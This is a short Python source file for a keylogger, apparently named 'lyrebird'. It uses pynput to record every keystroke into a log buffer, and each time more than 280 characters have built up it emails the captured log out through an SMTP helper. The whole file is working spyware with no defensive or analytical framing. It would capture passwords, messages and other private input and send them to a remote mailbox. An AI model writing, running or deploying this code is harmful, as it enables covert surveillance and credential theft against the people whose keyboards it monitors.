from pynput.keyboard import Key, Listener 
from util.smtp_mail import send_email
import logging
from util.logger_util import get_logger
import io

#Setting up the Logger
logger = get_logger('lyrebird', level=logging.DEBUG)
log_buffer = io.StringIO()
handler = logging.StreamHandler(log_buffer)
logger.setLevel(logging.DEBUG)
handler = logging.StreamHandler(log_buffer)

# File format
formatter = logging.Formatter(
    '%(asctime)s %(name)-12s %(levelname)-8s %(message)s',
    datefmt='%m-%d-%Y %H:%M'
)

#Handler
handler.setFormatter(formatter)
logger.addHandler(handler)

keys = ''

def on_press(key):
    print(key)
    global keys, count 
    keys += str(key)

    logger.info(keys)

    if len(keys) > 280:
        logger.info('Sent by email')
        log_content = log_buffer.getvalue()
        send_email(log_content)
        keys=''

try: 
    print('Listening the keys...')
    with Listener(on_press=on_press) as listener:
        listener.join()

except: 
    print("Key listener Stopped...")


if __name__ == '__main__':
    print("That's the wing function")

